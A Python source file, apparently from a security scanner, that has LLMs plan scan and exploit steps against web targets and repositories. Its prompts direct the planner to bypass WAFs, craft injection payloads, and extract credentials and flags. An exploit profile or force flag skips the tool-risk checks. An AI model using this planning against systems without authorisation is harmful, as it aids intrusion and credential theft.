from __future__ import annotations

from dataclasses import dataclass, field
import ast
import hashlib
import json
import os
from pathlib import Path
import re
import shlex
import string
from typing import Any
from urllib.parse import urlparse
from urllib.parse import urljoin
from urllib.parse import parse_qsl
from string import Formatter

from sage.llm.client import LLMClient
from sage.llm.client import LLMClientError
from sage.core.deterministic import validation_requests_for_endpoint
from sage.registry.loader import load_tools_manifest
from sage.registry.loader import load_scenarios_manifest
from sage.targets import detect_target_spec


@dataclass
class AdaptivePlannerSelfCorrection:
    """Adaptive planner with heuristic + LLM agentic next-step selection."""
    max_retries_per_tool: int = 1
    max_llm_steps: int = 7
    llm: LLMClient | None = None
    secondary_llm: LLMClient | None = None
    _retry_count: dict[str, int] = field(default_factory=dict)
    _llm_usable: bool | None = None
    _secondary_llm_usable: bool | None = None

    _fallback_tools: dict[str, list[str]] = field(
        default_factory=lambda: {
            "whatweb": ["httpx"],
            "katana": ["ffuf", "dirsearch"],
            "dalfox": ["xsstrike"],
            "tplmap": ["sqlmap"],
        }
    )

    @staticmethod
    def _normalize_targets(target: str) -> tuple[str, str, bool]:
        is_http_target = target.startswith("http://") or target.startswith("https://")
        parsed = urlparse(target if is_http_target else f"http://{target}")
        host = parsed.hostname or target
        web_target = target if is_http_target else f"http://{target}"
        return host, web_target, is_http_target

    @staticmethod
    def _instruction_tags(instruction: str) -> set[str]:
        text = (instruction or "").lower()
        tags: set[str] = set()
        if any(token in text for token in ["xss", "cross site"]):
            tags.add("xss")
        if any(token in text for token in ["sql", "sqli", "injection"]):
            tags.add("sqli")
        if any(token in text for token in ["graphql", "api"]):
            tags.add("api")
        if any(token in text for token in ["mcp", "model context protocol"]):
            tags.add("mcp")
            tags.add("api")
        if any(token in text for token in ["tls", "ssl", "https", "certificate"]):
            tags.add("tls")
        if any(token in text for token in ["crawl", "endpoint", "content discovery", "dir"]):
            tags.add("discovery")
        if any(token in text for token in ["browser", "render", "javascript", "js", "dom"]):
            tags.add("browser")
        if any(token in text for token in ["context-derived hypothesis", "use the local codebase as the primary guide", "authoritative", "repo-derived leads"]):
            tags.add("focused")
        if any(token in text for token in ["flag", "flag.txt", "wargame", "ctf", "dreamhack"]):
            tags.add("wargame")
        return tags

    @staticmethod
    def _has_explicit_port(target: str) -> bool:
        parsed = urlparse(target if target.startswith(("http://", "https://")) else f"http://{target}")
        return parsed.port is not None

    @staticmethod
    def _tool_policy(tool_meta: dict) -> tuple[bool, bool]:
        policy = tool_meta.get("policy", {})
        return bool(policy.get("destructive", False)), bool(policy.get("high_risk", False))

    def _allow_tool(self, tool_name: str, profile: str, force: bool, tools_manifest: dict) -> bool:
        tool_meta = tools_manifest.get("tools", {}).get(tool_name, {})
        destructive, high_risk = self._tool_policy(tool_meta)
        if force:
            return True
        if profile == "exploit":
            return True
        if profile == "normal":
            return not destructive
        return not destructive and not high_risk

    def _render_step(self, tool_name: str, target: str, params: dict | None = None) -> dict:
        payload = {
            "tool": tool_name,
            "target": target,
            "params": params or {},
            "time_based": True,
        }
        if tool_name == "ffuf":
            payload["params"] = {"wordlist": self._default_wordlist()}
        return payload

    @staticmethod
    def _mcp_payload(method: str, params: dict[str, Any] | None = None) -> str:
        return json.dumps(
            {
                "jsonrpc": "2.0",
                "id": 1,
                "method": method,
                "params": params or {},
            },
            ensure_ascii=True,
        )

    def _render_mcp_probe_step(
        self,
        target: str,
        method: str = "initialize",
        params: dict[str, Any] | None = None,
    ) -> dict:
        request_params = params
        if method == "initialize" and request_params is None:
            request_params = {
                "protocolVersion": "2025-03-26",
                "capabilities": {},
                "clientInfo": {"name": "sage", "version": "0.1"},
            }
        return {
            "tool": "mcp_probe",
            "target": target,
            "params": {
                "jsonrpc_method": method,
                "payload": self._mcp_payload(method, request_params),
            },
            "time_based": True,
        }

    @staticmethod
    def _render_command_template(command: str, context: dict[str, str]) -> str:
        rendered = command
        formatter = Formatter()
        try:
            fields = [field_name for _, field_name, _, _ in formatter.parse(command) if field_name]
        except ValueError:
            fields = []
            for key in context:
                placeholder = "{" + key + "}"
                if placeholder in command:
                    fields.append(key)
        for field_name in fields:
            if field_name not in context:
                continue
            rendered = rendered.replace("{" + field_name + "}", context[field_name])
        return rendered

    @staticmethod
    def _artifact_root(target: str) -> str:
        project_root = Path(__file__).resolve().parents[1]
        safe_target = str(target or "").replace("://", "_").replace("/", "_").replace(":", "_")
        return str(project_root / "artifacts" / safe_target / "poc")

    def _render_command_step(self, command: str, target: str, host_target: str, web_target: str) -> dict:
        target_kind = detect_target_spec(target).kind
        workdir = str(Path(target).expanduser().resolve()) if target_kind == "repo" else self._artifact_root(target)
        rendered_command = self._render_command_template(
            command,
            {
                "target": target,
                "host_target": host_target,
                "web_target": web_target,
                "artifact_root": self._artifact_root(target),
            },
        )
        return {
            "tool": "agent_shell",
            "target": target,
            "params": {"command": rendered_command, "workdir": workdir},
            "time_based": True,
        }

    @staticmethod
    def _looks_like_shell_command(command: str) -> bool:
        text = str(command or "").strip()
        if not text:
            return False
        first = text.split()[0].strip().lower()
        allowed_prefixes = {
            "python",
            "python3",
            "bash",
            "sh",
            "zsh",
            "ls",
            "cat",
            "sed",
            "rg",
            "grep",
            "find",
            "pwd",
            "curl",
            "pytest",
            "node",
            "php",
            "env",
            "mkdir",
            "cp",
            "mv",
            "chmod",
            "touch",
            "head",
            "tail",
            "awk",
            "xxd",
            "./",
        }
        if first in allowed_prefixes or first.startswith("./"):
            return True
        return any(token in text for token in ("|", "&&", ";", ">", "<", "$(", "`"))

    @staticmethod
    def _is_low_value_shell_command(command: str, target_kind: str) -> bool:
        text = str(command or "").strip()
        lowered = text.lower()
        if not text:
            return True
        if "import requests" in lowered and ("requests.get(" in lowered or "requests.post(" in lowered):
            return True
        if target_kind != "repo":
            return False
        if lowered in {"ls", "pwd"}:
            return True
        if lowered.startswith("cd ") and "&&" not in lowered:
            return True
        if lowered.startswith("cd ") and "&& ls" in lowered and "sed " not in lowered and "cat " not in lowered and "python" not in lowered:
            return True
        if lowered.startswith("find ") and "cat " not in lowered and "sed " not in lowered and "python" not in lowered:
            return True
        if lowered.startswith("ls ") and "app.py" not in lowered and "aescrypto" not in lowered and "guestbook" not in lowered:
            return True
        return False

    @staticmethod
    def _normalize_repo_command_as_tool(command: str, repo_target: str) -> dict[str, Any] | None:
        text = str(command or "").strip()
        if not text:
            return None
        lowered = text.lower()
        if lowered == "repo_index" or lowered.startswith("repo_index "):
            return {
                "tool": "repo_index",
                "target": repo_target,
                "params": {},
                "time_based": True,
            }
        if lowered.startswith("symbol_search"):
            match = re.search(r"(?:--query|-q)\s+(['\"]?)(.+?)\1(?:\s|$)", text)
            if not match:
                parts = text.split(None, 2)
                if len(parts) >= 2 and not parts[1].startswith("/"):
                    query = parts[1].strip().strip("'\"")
                else:
                    query = ""
            else:
                query = match.group(2).strip()
            if query:
                return {
                    "tool": "symbol_search",
                    "target": repo_target,
                    "params": {"query": query},
                    "time_based": True,
                }
        return None

    def _render_structure(self, value: Any, context: dict[str, str]) -> Any:
        if isinstance(value, str):
            return self._render_command_template(value, context)
        if isinstance(value, dict):
            return {str(key): self._render_structure(item, context) for key, item in value.items()}
        if isinstance(value, list):
            return [self._render_structure(item, context) for item in value]
        return value

    def _render_http_request_step(
        self,
        request_payload: dict[str, Any],
        target: str,
        host_target: str,
        web_target: str,
    ) -> dict:
        context = {
            "target": target,
            "host_target": host_target,
            "web_target": web_target,
        }
        request_cfg = self._render_structure(request_payload, context)
        request_cfg = request_cfg if isinstance(request_cfg, dict) else {}
        request_cfg.setdefault("method", "GET")
        return {
            "tool": "http_request",
            "target": target,
            "params": request_cfg,
            "time_based": True,
        }

    def _render_form_submit_step(
        self,
        request_payload: dict[str, Any],
        target: str,
        host_target: str,
        web_target: str,
    ) -> dict:
        context = {
            "target": target,
            "host_target": host_target,
            "web_target": web_target,
        }
        request_cfg = self._render_structure(request_payload, context)
        request_cfg = request_cfg if isinstance(request_cfg, dict) else {}
        return {
            "tool": "form_submit",
            "target": target,
            "params": request_cfg,
            "time_based": True,
        }

    def _render_browser_visit_step(
        self,
        request_payload: dict[str, Any],
        target: str,
        host_target: str,
        web_target: str,
    ) -> dict:
        context = {
            "target": target,
            "host_target": host_target,
            "web_target": web_target,
        }
        request_cfg = self._render_structure(request_payload, context)
        request_cfg = request_cfg if isinstance(request_cfg, dict) else {}
        return {
            "tool": "browser_visit",
            "target": target,
            "params": request_cfg,
            "time_based": True,
        }

    @staticmethod
    def _repo_recursive_dump_command(repo_root: str) -> str:
        repo = shlex.quote(str(Path(repo_root).expanduser().resolve()))
        return (
            f"find {repo} "
            "\\( -path '*/.git/*' -o -path '*/__pycache__/*' -o -name '*.pyc' \\) -prune -o "
            "-type f -print | sort | "
            "while read -r f; do "
            "printf '===== FILE: %s =====\\n' \"$f\"; "
            "cat \"$f\"; "
            "printf '\\n'; "
            "done"
        )

    def _repo_recursive_dump_step(self, repo_root: str, rationale: str) -> dict:
        return {
            "tool": "agent_shell",
            "target": str(Path(repo_root).expanduser().resolve()),
            "params": {
                "command": self._repo_recursive_dump_command(repo_root),
                "workdir": str(Path(repo_root).expanduser().resolve()),
            },
            "time_based": True,
            "planner_source": "bootstrap",
            "planner_rationale": rationale,
        }

    @staticmethod
    def _repo_observation_paths(observations: list[dict]) -> list[str]:
        paths: list[str] = []
        for item in observations:
            obs_type = str(item.get("type", "")).strip().lower()
            value = str(item.get("value", "") or "")
            if not value:
                continue
            candidate = ""
            if obs_type in {"risky_symbol", "symbol", "symbol_match"} and "@" in value:
                candidate = value.split("@", 1)[1].split(":", 1)[0].strip()
            elif obs_type == "code_snippet":
                header = value.splitlines()[0].strip()
                candidate = header.split(":", 1)[0].strip()
            if not candidate or candidate.startswith("/"):
                continue
            if any(token in candidate for token in ("..", "\x00")):
                continue
            if candidate not in paths:
                paths.append(candidate)
        return paths

    def _repo_content_followups(
        self,
        repo_root: str,
        observations: list[dict],
        exit_code: int,
        tool: str,
    ) -> list[dict]:
        repo_path = Path(repo_root).expanduser().resolve()
        rel_paths = self._repo_observation_paths(observations)
        if not rel_paths:
            return []

        prioritized: list[str] = []
        util_dirs: list[Path] = []
        for rel_path in rel_paths:
            rel_lower = rel_path.lower()
            full_path = (repo_path / rel_path).resolve()
            try:
                full_path.relative_to(repo_path)
            except ValueError:
                continue
            if not full_path.exists() or not full_path.is_file():
                continue
            if rel_path not in prioritized:
                if rel_lower.endswith("app.py") or "/app.py" in rel_lower or rel_lower.startswith("app.py"):
                    prioritized.insert(0, rel_path)
                else:
                    prioritized.append(rel_path)
            for part in Path(rel_path).parts[:-1]:
                if part.lower() == "util":
                    util_dir = (repo_path / Path(rel_path).parent).resolve()
                    try:
                        util_dir.relative_to(repo_path)
                    except ValueError:
                        continue
                    if util_dir not in util_dirs and util_dir.is_dir():
                        util_dirs.append(util_dir)

        next_steps: list[dict] = []
        seen_commands: set[str] = set()
        for rel_path in prioritized[:3]:
            full_path = (repo_path / rel_path).resolve()
            command = (
                f"printf '===== FILE: %s =====\\n' {shlex.quote(rel_path)}; "
                f"sed -n '1,260p' {shlex.quote(str(full_path))}"
            )
            if command in seen_commands:
                continue
            seen_commands.add(command)
            next_steps.append(
                {
                    "tool": "agent_shell",
                    "target": str(repo_path),
                    "params": {"command": command, "workdir": str(repo_path)},
                    "time_based": True,
                    "planner_source": "heuristic",
                    "planner_rationale": f"read relevant source file after {tool} exit={exit_code}",
                }
            )

        for util_dir in util_dirs[:1]:
            command = (
                f"find {shlex.quote(str(util_dir))} -maxdepth 2 -type f \\( -name '*.py' -o -name '*.pyw' \\) | sort | "
                "while read -r f; do printf '===== FILE: %s =====\\n' \"$f\"; sed -n '1,220p' \"$f\"; printf '\\n'; done"
            )
            if command in seen_commands:
                continue
            seen_commands.add(command)
            next_steps.append(
                {
                    "tool": "agent_shell",
                    "target": str(repo_path),
                    "params": {"command": command, "workdir": str(repo_path)},
                    "time_based": True,
                    "planner_source": "heuristic",
                    "planner_rationale": f"read utility source files after {tool} exit={exit_code}",
                }
            )
        return next_steps

    @staticmethod
    def _extract_endpoints(observations: list[dict]) -> list[str]:
        endpoints: list[str] = []
        for item in observations:
            if str(item.get("type", "")) != "endpoint":
                continue
            value = str(item.get("value", "")).strip()
            if not value:
                continue
            endpoints.append(value)
        deduped: list[str] = []
        seen: set[str] = set()
        for endpoint in endpoints:
            if endpoint in seen:
                continue
            seen.add(endpoint)
            deduped.append(endpoint)
        return deduped

    @staticmethod
    def _canonical_endpoint(value: str) -> str:
        text = str(value or "").strip()
        if not text:
            return ""
        if text.startswith(("http://", "https://")):
            parsed = urlparse(text)
            path = parsed.path or "/"
            if path != "/" and path.endswith("/"):
                path = path.rstrip("/")
            return f"{parsed.scheme}://{parsed.netloc}{path}"
        return text.rstrip("/") or text

    @staticmethod
    def _step_url(step: dict) -> str:
        target = str(step.get("target", "") or "")
        params = step.get("params", {}) if isinstance(step.get("params", {}), dict) else {}
        url = str(params.get("url", "") or "").strip()
        if url:
            return url
        path = str(params.get("path", "") or "").strip()
        if not path:
            return target
        if path.startswith(("http://", "https://")):
            return path
        return urljoin(target.rstrip("/") + "/", path.lstrip("/"))

    @staticmethod
    def _truncate_text(text: str, limit: int = 2000) -> str:
        if len(text) <= limit:
            return text
        return text[:limit]

    @staticmethod
    def _safe_json_structure(raw: Any) -> Any | None:
        if isinstance(raw, (dict, list)):
            return raw
        text = str(raw or "").strip()
        if not text:
            return None
        try:
            return json.loads(text)
        except Exception:
            pass
        try:
            return ast.literal_eval(text)
        except Exception:
            return None

    def _normalize_llm_steps(
        self,
        llm_result: dict[str, Any],
        host_target: str,
        web_target: str,
        completed_tools: set[str],
        pending_tools: set[str],
        profile: str,
        force: bool,
        tools_manifest: dict,
        planner_source: str = "agentic_primary",
        planner_rationale: str = "",
        planner_review_rationale: str = "",
    ) -> list[dict]:
        next_steps = llm_result.get("next_steps", [])
        if not isinstance(next_steps, list):
            return []
        llm_rationale = llm_result.get("rationale", "")
        llm_rationale_text = llm_rationale if isinstance(llm_rationale, str) else json.dumps(llm_rationale, ensure_ascii=True)

        manifest_tools = tools_manifest.get("tools", {})
        normalized: list[dict] = []
        temp_pending = set(pending_tools)
        temp_pending_step_signatures: set[str] = set()

        def _step_signature(step_item: dict) -> str:
            try:
                params_text = json.dumps(step_item.get("params", {}), sort_keys=True, ensure_ascii=True)
            except TypeError:
                params_text = str(step_item.get("params", {}))
            return f"{step_item.get('tool', '')}|{step_item.get('target', '')}|{params_text}"

        for item in next_steps[: self.max_llm_steps]:
            if not isinstance(item, dict):
                continue
            tool_name = str(item.get("tool", "")).strip()
            command = str(item.get("command", "")).strip()
            action = str(item.get("action", "")).strip().lower()
            request_payload = item.get("request", {})
            if not tool_name or tool_name not in manifest_tools:
                tool_name = ""

            target_selector = str(item.get("target", "web")).strip().lower()
            if target_selector in {"host", "ip"}:
                step_target = host_target
            elif target_selector in {"target", "same"}:
                step_target = host_target if "://" not in host_target and host_target.count(".") < 2 else web_target
            else:
                step_target = web_target

            if action == "mcp_call":
                if "mcp_probe" not in manifest_tools:
                    continue
                method_name = ""
                method_params: dict[str, Any] | None = None
                if isinstance(request_payload, dict):
                    method_name = str(request_payload.get("method", "")).strip()
                    raw_params = request_payload.get("params", {})
                    method_params = raw_params if isinstance(raw_params, dict) else {}
                if not method_name:
                    method_name = str(item.get("method", "")).strip()
                if not method_name:
                    continue
                rendered_step = self._render_mcp_probe_step(
                    target=step_target,
                    method=method_name,
                    params=method_params,
                )
                rendered_step["planner_source"] = planner_source
                rendered_step["planner_rationale"] = planner_rationale or llm_rationale_text
                if planner_review_rationale:
                    rendered_step["planner_review_rationale"] = planner_review_rationale
                normalized.append(rendered_step)
                temp_pending.add(f"mcp_probe:{method_name}")
                continue

            if action in {"http_request", "form_submit", "browser_visit"} or isinstance(request_payload, dict) and request_payload:
                request_tool = "http_request"
                if action == "form_submit":
                    request_tool = "form_submit"
                elif action == "browser_visit":
                    request_tool = "browser_visit"
                if request_tool not in manifest_tools:
                    continue
                if not self._allow_tool(request_tool, profile=profile, force=force, tools_manifest=tools_manifest):
                    continue
                if request_tool == "form_submit":
                    rendered_step = self._render_form_submit_step(
                            request_payload=request_payload if isinstance(request_payload, dict) else {},
                            target=step_target,
                            host_target=host_target,
                            web_target=web_target,
                        )
                elif request_tool == "browser_visit":
                    rendered_step = self._render_browser_visit_step(
                            request_payload=request_payload if isinstance(request_payload, dict) else {},
                            target=step_target,
                            host_target=host_target,
                            web_target=web_target,
                        )
                else:
                    rendered_step = self._render_http_request_step(
                            request_payload=request_payload if isinstance(request_payload, dict) else {},
                            target=step_target,
                            host_target=host_target,
                            web_target=web_target,
                        )
                rendered_step["planner_source"] = planner_source
                rendered_step["planner_rationale"] = planner_rationale or llm_rationale_text
                if planner_review_rationale:
                    rendered_step["planner_review_rationale"] = planner_review_rationale
                rendered_signature = _step_signature(rendered_step)
                if rendered_signature in temp_pending_step_signatures:
                    continue
                normalized.append(rendered_step)
                temp_pending_step_signatures.add(rendered_signature)
                continue

            if command:
                command_tool = "agent_shell"
                if command_tool not in manifest_tools:
                    continue
                if detect_target_spec(step_target).kind == "repo":
                    normalized_repo_tool = self._normalize_repo_command_as_tool(command, step_target)
                    if normalized_repo_tool is not None:
                        normalized_repo_tool["planner_source"] = planner_source
                        normalized_repo_tool["planner_rationale"] = planner_rationale or llm_rationale_text
                        if planner_review_rationale:
                            normalized_repo_tool["planner_review_rationale"] = planner_review_rationale
                        rendered_signature = _step_signature(normalized_repo_tool)
                        if rendered_signature in temp_pending_step_signatures:
                            continue
                        normalized.append(normalized_repo_tool)
                        temp_pending_step_signatures.add(rendered_signature)
                        continue
                    if not self._looks_like_shell_command(command):
                        continue
                if self._is_low_value_shell_command(command, detect_target_spec(step_target).kind):
                    continue
                if not self._allow_tool(command_tool, profile=profile, force=force, tools_manifest=tools_manifest):
                    continue
                rendered_step = self._render_command_step(
                        command=command,
                        target=step_target,
                        host_target=host_target,
                        web_target=web_target,
                    )
                rendered_step["planner_source"] = planner_source
                rendered_step["planner_rationale"] = planner_rationale or llm_rationale_text
                if planner_review_rationale:
                    rendered_step["planner_review_rationale"] = planner_review_rationale
                rendered_signature = _step_signature(rendered_step)
                if rendered_signature in temp_pending_step_signatures:
                    continue
                normalized.append(rendered_step)
                temp_pending_step_signatures.add(rendered_signature)
                continue

            if not tool_name:
                continue
            if tool_name in completed_tools or tool_name in temp_pending:
                continue
            if not self._allow_tool(tool_name, profile=profile, force=force, tools_manifest=tools_manifest):
                continue
            params = item.get("params", {})
            params = params if isinstance(params, dict) else {}
            rendered_step = self._render_step(tool_name, step_target, params)
            rendered_step["planner_source"] = planner_source
            rendered_step["planner_rationale"] = planner_rationale or llm_rationale_text
            if planner_review_rationale:
                rendered_step["planner_review_rationale"] = planner_review_rationale
            normalized.append(rendered_step)
            temp_pending.add(tool_name)
        return normalized

    @staticmethod
    def _role_configured(prefix: str) -> bool:
        keys = ["BASE_URL", "MODEL", "API_KEY", "PROVIDER", "TIMEOUT_SEC"]
        return any(f"{prefix}_{key}" in os.environ for key in keys)

    @staticmethod
    def _secondary_planner_enabled() -> bool:
        return os.environ.get("SAGE_ENABLE_SECONDARY_PLANNER", "").strip().lower() in {"1", "true", "yes", "on"}

    @staticmethod
    def _offline_mode_enabled() -> bool:
        return os.environ.get("SAGE_OFFLINE_MODE", "").strip().lower() in {"1", "true", "yes", "on"}

    def _planner_clients(self) -> list[tuple[str, LLMClient]]:
        primary = self.llm or LLMClient.from_env("SAGE_PLANNER_LLM")
        clients: list[tuple[str, LLMClient]] = [("planner_primary", primary)]
        if not self._secondary_planner_enabled():
            return clients
        if self.secondary_llm is not None:
            clients.append(("planner_secondary", self.secondary_llm))
        elif self._role_configured("SAGE_PLANNER_SECONDARY_LLM"):
            clients.append(("planner_secondary", LLMClient.from_env("SAGE_PLANNER_SECONDARY_LLM", fallback_prefix="SAGE_LLM")))
        return clients

    def _review_llm_result(
        self,
        target: str,
        current_step: dict,
        observations: list[dict],
        completed_tools: set[str],
        pending_tools: set[str],
        primary_result: dict[str, Any],
        host_target: str,
        web_target: str,
        profile: str,
        force: bool,
        tools_manifest: dict,
    ) -> list[dict]:
        if self._secondary_llm_usable is False:
            return self._normalize_llm_steps(
                llm_result=primary_result,
                host_target=host_target,
                web_target=web_target,
                completed_tools=completed_tools,
                pending_tools=pending_tools,
                profile=profile,
                force=force,
                tools_manifest=tools_manifest,
                planner_source="agentic_primary",
                planner_rationale=str(primary_result.get("rationale", "") or ""),
            )

        clients = self._planner_clients()
        if len(clients) < 2:
            return self._normalize_llm_steps(
                llm_result=primary_result,
                host_target=host_target,
                web_target=web_target,
                completed_tools=completed_tools,
                pending_tools=pending_tools,
                profile=profile,
                force=force,
                tools_manifest=tools_manifest,
                planner_source="agentic_primary",
                planner_rationale=str(primary_result.get("rationale", "") or ""),
            )

        review_client = clients[1][1]
        review_prompt = (
            "You are the second planner in a two-model security workflow. "
            "Review the first planner's proposed steps, remove noisy or unsafe steps, and improve the plan if needed. "
            "Return strict JSON with keys: rationale, next_steps. "
            "Each step must follow the same schema as the first planner output."
        )
        review_user_prompt = {
            "target": target,
            "current_step": {
                "tool": current_step.get("tool"),
                "target": current_step.get("target"),
            },
            "observations": observations[:20],
            "completed_tools": sorted(list(completed_tools)),
            "pending_tools": sorted(list(pending_tools)),
            "first_planner_output": primary_result,
        }
        try:
            reviewed = review_client.generate_json(
                system_prompt=review_prompt,
                user_prompt=json.dumps(review_user_prompt, ensure_ascii=True),
            )
            self._secondary_llm_usable = True
            normalized = self._normalize_llm_steps(
                llm_result=reviewed,
                host_target=host_target,
                web_target=web_target,
                completed_tools=completed_tools,
                pending_tools=pending_tools,
                profile=profile,
                force=force,
                tools_manifest=tools_manifest,
                planner_source="agentic_dual",
                planner_rationale=str(primary_result.get("rationale", "") or ""),
                planner_review_rationale=str(reviewed.get("rationale", "") or ""),
            )
            if normalized:
                return normalized
        except LLMClientError:
            self._secondary_llm_usable = False

        return self._normalize_llm_steps(
            llm_result=primary_result,
            host_target=host_target,
            web_target=web_target,
            completed_tools=completed_tools,
            pending_tools=pending_tools,
            profile=profile,
            force=force,
            tools_manifest=tools_manifest,
            planner_source="agentic_primary",
            planner_rationale=str(primary_result.get("rationale", "") or ""),
        )

    def _llm_agent_next_steps(
        self,
        target: str,
        step: dict,
        result: dict,
        observations: list[dict],
        completed_tools: set[str],
        pending_tools: set[str],
        profile: str,
        scan_mode: str,
        instruction: str,
        force: bool,
        kg: Any | None = None,
    ) -> list[dict]:
        if detect_target_spec(target).kind != "web":
            return []
        if self._offline_mode_enabled():
            return []
        if self._llm_usable is False:
            return []

        tools_manifest = load_tools_manifest()
        available_tools = sorted(list(tools_manifest.get("tools", {}).keys()))
        host_target, web_target, _ = self._normalize_targets(target)
        client = self._planner_clients()[0][1]

        exit_code = result.get("exit_code")
        adaptive_instruction = ""
        if exit_code != 0:
            adaptive_instruction = "The previous step FAILED. Analyze stderr/stdout to bypass the issue (e.g., WAF, timeout, missing param) or suggest an alternative tool. "

        system_prompt = (
            "You are an autonomous security scan planner. "
            "Your recon role is to find vulnerability candidates, not to make the final vulnerability judgment. "
            "Only produce candidates and follow-up steps grounded in evidence; mark uncertain parts as unknown and preserve source, sink, controls, missing evidence, and false-positive reasons for Claude validation. "
            "Return strict JSON with keys: rationale, next_steps. "
            "next_steps must be a list of up to 5 items. "
            "Each item must contain either tool, command, action=http_request, action=form_submit, action=browser_visit, or action=mcp_call. "
            "tool items use keys: tool, target, params. "
            "command items use keys: command, target. "
            "http_request items use keys: action, target, request. "
            "form_submit items use keys: action, target, request, where request can contain source_url, action, form_index, method, and fields. "
            "browser_visit items use keys: action, target, request, where request can contain url or path and optional fill/click selectors. "
            "mcp_call items use keys: action=mcp_call, target, request where request must contain method and optional params. "
            "request may contain method, path or url, params, data, json, headers. "
            "target must be one of: host, web, same, target. "
            "For command items, prefer concrete shell commands and you may use placeholders "
            "{host_target}, {web_target}, {target}, or {artifact_root}. "
            "Prefer structured http_request actions for web interaction, keep noise low, and avoid destructive commands. "
            "When forms or parameters are visible, prefer explicit request fields instead of generic revisit steps. "
            "For high-signal endpoints such as login, graphql, sqli, ssti, lfi, ssrf, command, cmd, or redirect flows, "
            "propose concrete validation payloads in params/data/fields when you have enough context from observations. "
            "If you do not have enough context for a concrete payload, prefer a conservative follow-up over guessing. "
            "If the profile is exploit or the instruction asks for PoC, solve, script generation, or flag capture, "
            "you may propose agent_shell steps that create helper files under {artifact_root}, run them, and capture stdout/stderr as proof. "
            "If the observations, stdout/stderr, source snippets, or instruction suggest crypto-oracle behavior, credential recovery, or a likely flag/challenge secret, "
            "prefer concrete extraction and proof over more reconnaissance, and treat recovered flag-like values as the primary goal. "
            "If the instruction contains VERIFICATION_HANDOFF_JSON, treat it as authoritative Claude review state: continue from its phase, execute its next actions, and do not stop at explanation. "
            "If the instruction indicates wargame mode, prioritize credentials, secrets, flags, flag.txt, and shortest exploit path over generic enumeration. "
            "When MCP observations are present, prefer mcp_call actions for initialize, tools/list, resources/list, prompts/list, "
            "and safe read-only tools/call follow-ups over generic web crawling. "
            f"{adaptive_instruction}"
        )
        mcp_observations = [item for item in observations[:30] if any(token in str(item.get("type", "")) for token in ("mcp",)) or str(item.get("type", "")) in {"capability", "exposure", "service"}]
        visible_forms = [
            self._safe_json_structure(item.get("value", ""))
            for item in observations[:30]
            if str(item.get("type", "")) == "form"
        ]
        visible_forms = [item for item in visible_forms if isinstance(item, dict)]
        
        kg_summary = kg.summary() if kg and hasattr(kg, "summary") else {}

        user_prompt = {
            "target": target,
            "profile": profile,
            "scan_mode": scan_mode,
            "instruction": instruction,
            "global_knowledge_graph": kg_summary,
            "current_step": {
                "tool": step.get("tool"),
                "target": step.get("target"),
                "exit_code": exit_code,
            },
            "observations": observations[:20],
            "visible_forms": visible_forms[:10],
            "visible_parameters": [
                str(item.get("value", ""))
                for item in observations[:30]
                if str(item.get("type", "")) == "parameter"
            ][:20],
            "stdout": self._truncate_text(str(result.get("stdout", ""))),
            "stderr": self._truncate_text(str(result.get("stderr", ""))),
            "completed_tools": sorted(list(completed_tools)),
            "pending_tools": sorted(list(pending_tools)),
            "available_tools": available_tools,
            "available_actions": ["http_request", "form_submit", "browser_visit", "mcp_call"],
            "mcp_context": {
                "observations": mcp_observations,
                "tool_call_candidates": [
                    str(item.get("value", ""))
                    for item in observations[:30]
                    if str(item.get("type", "")) == "service" and str(item.get("value", "")).startswith("tool_call_candidate:")
                ],
            },
        }

        try:
            llm_result = client.generate_json(system_prompt=system_prompt, user_prompt=json.dumps(user_prompt, ensure_ascii=True))
            self._llm_usable = True
            return self._review_llm_result(
                target=target,
                current_step=step,
                observations=observations,
                completed_tools=completed_tools,
                pending_tools=pending_tools,
                primary_result=llm_result,
                host_target=host_target,
                web_target=web_target,
                profile=profile,
                force=force,
                tools_manifest=tools_manifest,
            )
        except LLMClientError:
            self._llm_usable = False
            return []

    def _llm_repo_next_steps(
        self,
        target: str,
        step: dict,
        result: dict,
        observations: list[dict],
        completed_tools: set[str],
        pending_tools: set[str],
        profile: str,
        instruction: str,
        force: bool,
        kg: Any | None = None,
    ) -> list[dict]:
        if self._offline_mode_enabled():
            return []
        if self._llm_usable is False:
            return []
        tools_manifest = load_tools_manifest()
        available_tools = ["repo_index", "symbol_search", "agent_shell"]
        client = self._planner_clients()[0][1]

        exit_code = result.get("exit_code")
        adaptive_instruction = ""
        if exit_code != 0:
            adaptive_instruction = "The previous step FAILED. Analyze stderr/stdout to bypass the issue or propose an alternative action. "

        system_prompt = (
            "You are an autonomous repository security planner. "
            "Your recon role is to find vulnerability candidates, not to make the final vulnerability judgment. "
            "Only produce candidates and follow-up steps grounded in evidence; mark uncertain parts as unknown and preserve source, sink, controls, missing evidence, and false-positive reasons for Claude validation. "
            "Return strict JSON with keys: rationale, next_steps. "
            "next_steps must be a list of up to 5 items. "
            "Each item must contain either tool or command. "
            "Prefer repo_index, symbol_search, and precise rg/python/bash commands that materially advance validation. "
            "If the profile is exploit or the instruction asks for PoC, solve, flag, local run, or execution, "
            "you may propose concrete agent_shell commands to run the local app, create small helper scripts, execute tests, "
            "or produce a solve.py under {artifact_root} and run it. "
            "If source code or execution output suggests a likely flag, challenge secret, or recoverable credential, "
            "prioritize extracting it and capturing the exact proof instead of stopping at suspicion. "
            "If the instruction contains VERIFICATION_HANDOFF_JSON or a wargame objective, follow the phase order strictly: read_code -> extract_values -> build_payload -> execute_poc -> validate_response. "
            "Avoid destructive commands and keep noise low. "
            f"{adaptive_instruction}"
        )

        kg_summary = kg.summary() if kg and hasattr(kg, "summary") else {}

        user_prompt = {
            "target": target,
            "profile": profile,
            "instruction": instruction,
            "global_knowledge_graph": kg_summary,
            "current_step": {
                "tool": step.get("tool"),
                "target": step.get("target"),
                "exit_code": exit_code,
            },
            "observations": observations[:20],
            "stdout": self._truncate_text(str(result.get("stdout", ""))),
            "stderr": self._truncate_text(str(result.get("stderr", ""))),
            "completed_tools": sorted(list(completed_tools)),
            "pending_tools": sorted(list(pending_tools)),
            "available_tools": available_tools,
        }
        try:
            llm_result = client.generate_json(system_prompt=system_prompt, user_prompt=json.dumps(user_prompt, ensure_ascii=True))
            self._llm_usable = True
            reviewed = self._review_llm_result(
                target=target,
                current_step=step,
                observations=observations,
                completed_tools=completed_tools,
                pending_tools=pending_tools,
                primary_result=llm_result,
                host_target=target,
                web_target=target,
                profile=profile,
                force=force,
                tools_manifest=tools_manifest,
            )
            return [item for item in reviewed if item.get("tool") in {"repo_index", "symbol_search", "agent_shell"}]
        except LLMClientError:
            self._llm_usable = False
            return []

    @staticmethod
    def _default_wordlist() -> str:
        import os
        from pathlib import Path
